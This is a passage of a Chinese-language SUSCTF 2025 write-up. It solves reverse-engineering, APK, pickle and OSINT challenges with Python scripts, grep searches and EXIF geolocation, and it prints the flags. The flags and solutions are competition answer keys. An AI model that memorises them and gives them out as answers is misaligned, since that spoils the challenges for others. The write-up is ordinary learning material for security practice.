            yield val, f"({nums[0]}{ops[0]}{nums[1]}){ops[1]}{nums[2]}"

        # a op1 (b op2 c)
        if len(nums) == 3:
            if ops[1] == '+':
                val = nums[1] + nums[2]
            elif ops[1] == '-':
                val = nums[1] - nums[2]
            else:
                val = nums[1] * nums[2]
            if ops[0] == '+':
                val = nums[0] + val
            elif ops[0] == '-':
                val = nums[0] - val
            else:
                val = nums[0] * val
            yield val, f"{nums[0]}{ops[0]}({nums[1]}{ops[1]}{nums[2]})"


print("搜索表达式...")
found = False
for nums in itertools.product(digits, repeat=3):
    for ops in itertools.product(operators, repeat=2):
        for val, expr in evaluate_with_parentheses(nums, ops):
            if val == target:
                print(f"找到: {expr} = {val}")
                found = True

for nums in itertools.product(digits, repeat=4):
    for ops in itertools.product(operators, repeat=3):
        try:
            val = evaluate_expression(nums, ops)
            if val == target:
                expr = f"{nums[0]}{''.join(f'{ops[i]}{nums[i+1]}' for i in range(len(ops)))}"
                print(f"找到: {expr} = {val}")
                found = True
        except:
            pass

if not found:
    print("未找到精确匹配 8888 的表达式")
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image49.png" alt="SUSCTF 原稿截图 50">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image50.png" alt="SUSCTF 原稿截图 51">
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image51.png" alt="SUSCTF 原稿截图 52">
</details>

然后 python跑一跑吧，脑子有点难想……


得到表达式：121\*112-212\*22

输入到网站上就可以得到flag啦

### 9 flagchecker

开始接触时间（原稿记录）：2025/9/27 17:00

下载flagchecker.exe,安装好IDA Pro


```c
_BOOL8 __fastcall check_password(const char *a1)
{
    _QWORD Buf2[4];       // [rsp+20h] [rbp-40h] BYREF
    char Destination[32]; // [rsp+40h] [rbp-20h] BYREF

    Buf2[0] = 0x7D4C565D4168617ELL;
    Buf2[1] = 0x24301A5231302973LL;
    Buf2[2] = 0xD3C393EAE0EEF218uLL;
    if (strlen(a1) != 24)
        return 0;
    strncpy(Destination, a1, 0x18u);
    Destination[24] = 0;
    transform(Destination, 24);
    return memcmp_0(Destination, Buf2, 0x18u) == 0;
}
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image52.png" alt="SUSCTF 原稿截图 53">
</details>

检查check_password函数，反编译


```c
__int64 __fastcall transform(__int64 a1, int a2)
{
    __int64 result; // rax
    unsigned int i; // [rsp+Ch] [rbp-4h]

    for (i = 0; ; ++i)
    {
        result = i;
        if ((int)i >= a2)
            break;
        *(_BYTE *)((int)i + a1) ^= 7 * i + 13;
    }
    return result;
}
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image53.png" alt="SUSCTF 原稿截图 54">
</details>

检查transform函数，反编译


XOR 是对称的，用同样的密钥再次 XOR 可以还原。`Buf2` 的硬编码数据：

```c
Buf2[0] = 0x7D4C565D4168617ELL;  // 7E 61 68 41 5D 56 4C 7D
Buf2[1] = 0x24301A5231302973LL;  // 73 29 30 31 52 1A 30 24
Buf2[2] = 0xD3C393EAE0EEF218uLL; // 18 F2 EE E0 EA 93 C3 D3
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image54.png" alt="SUSCTF 原稿截图 55">
</details>

这是一个XOR加密。


```python
encoded_data = bytes.fromhex("7E6168415D564C7D73293031521A302418F2EEE0EA93C3D3")


def transform(data):
    result = bytearray()
    for i in range(len(data)):
        result.append(data[i] ^ (7 * i + 13) & 0xFF)
    return result


flag_bytes = transform(encoded_data)
flag = flag_bytes.decode('ascii')
print(flag)
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image55.png" alt="SUSCTF 原稿截图 56">
</details>


得到flag：susctf{X0r_4nd_m3mcmp_ftw}

### 14 hiandroid

开始接触时间（原稿记录）：2025/9/30 13:00

拿到一个apk还是有点懵，我以为电脑拿apk没办法的。原来apk本质上只是一个zip呀~

Zip，那解压必不可少。只是解压解压就发现问题了……有重名文件！极其可疑……


```python
import zipfile
import os

zip_file = "hiandroid.zip"
extract_dir = "apk_out_all"

if not os.path.exists(extract_dir):
    os.makedirs(extract_dir)

with zipfile.ZipFile(zip_file, 'r') as zf:
    for i, info in enumerate(zf.infolist()):
        # 生成唯一文件名，但去掉路径分隔符
        clean_name = info.filename.replace('/', '_').replace('\\', '_')
        base, ext = os.path.splitext(clean_name)
        new_name = f"{base}_{i:04d}{ext}"
        output_path = os.path.join(extract_dir, new_name)

        with zf.open(info) as source:
            with open(output_path, 'wb') as target:
                target.write(source.read())
        print(f"Extracted: {new_name}")

print("所有文件已解压到", extract_dir)
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image56.png" alt="SUSCTF 原稿截图 57">
</details>

写了一个解压脚本，可以自动重命名……

接下来呢？当然是继续找那些重名文件了!感觉现在变成一个隐写题了。

可是……直接搜到了

Git Bash输入：

grep -r "flag" . 2\>/dev/null

grep -r "ctf" . 2\>/dev/null

grep -r "sus" . 2\>/dev/null

返回：

Binary file ./classes_0004.dex matches Binary file ./resources_0838.arsc matches Binary file ./res_v9_0792.xml matches Binary file ./classes_0004.dex matches Binary file ./resources_0838.arsc matches Binary file ./res_v9_0792.xml matches Binary file ./classes_0004.dex matches Binary file ./resources_0838.arsc matches Binary file ./res_v9_0792.xml matches

那还有啥好说的，直接检查呗

cat res_v9_0792.xml \| grep -a "ctf"

呃这就出来了……

<span class="mark">susctf-318 susctf{h1dd3n_1n_4ndr01d_l4y0ut}A出题人把flag隐藏了所以你现在看不见它</span>

我一开始还怕像某个不好的出题人一样，搞个假flag呢~抱着试一试的心态，竟然就通过了hhh

### 8 酸黄瓜

开始接触时间（原稿记录）：2025/9/27/11:00

利用python反序列化：


```python
import pickle

data = b'\x80\x05\x951\x00\x00\x00\x00\x00\x00\x00]\x94(KsKuKsKcKtKfK{K1KmK_KPK1KcKkKlK3KdK_KuKWKuK}e.'
obj = pickle.loads(data)
print(obj)
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image57.png" alt="SUSCTF 原稿截图 58">
</details>

几秒的事儿，这是真的“秒”了

``` text
susctf{1m_P1ckl3d_uWu}
```

## OSINT

### 4 ez_osint

开始接触时间（原稿记录）：2025/9/22 11:00

![SUSCTF 原稿截图 59](/images/wp-drafts/SUSCTF2025-wp-Rekjo/image58.png)首先解压zip得到任务：

肉眼查看flower.jpg 未得到有用信息

开大招：查看EXIF信息 [EXIF / File Metadata Viewer](https://exif.tools/)

找到经纬度信息：32º 3' 29.39" N, 118º 47' 23.40" E

定位在南京市东南大学牌区内，接着就去校园里找找找！

和石碑确认过眼神，在网上搜到其正式名称，随后python计算md5：


```python
import hashlib

test_strings = ['“功不唐捐”海纳百川泰山石']
for s in test_strings:
    md5 = hashlib.md5(s.encode()).hexdigest()
    print(f"{s}: {md5}")
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/SUSCTF2025-wp-Rekjo/image59.png" alt="SUSCTF 原稿截图 60">
</details>


得到flag！
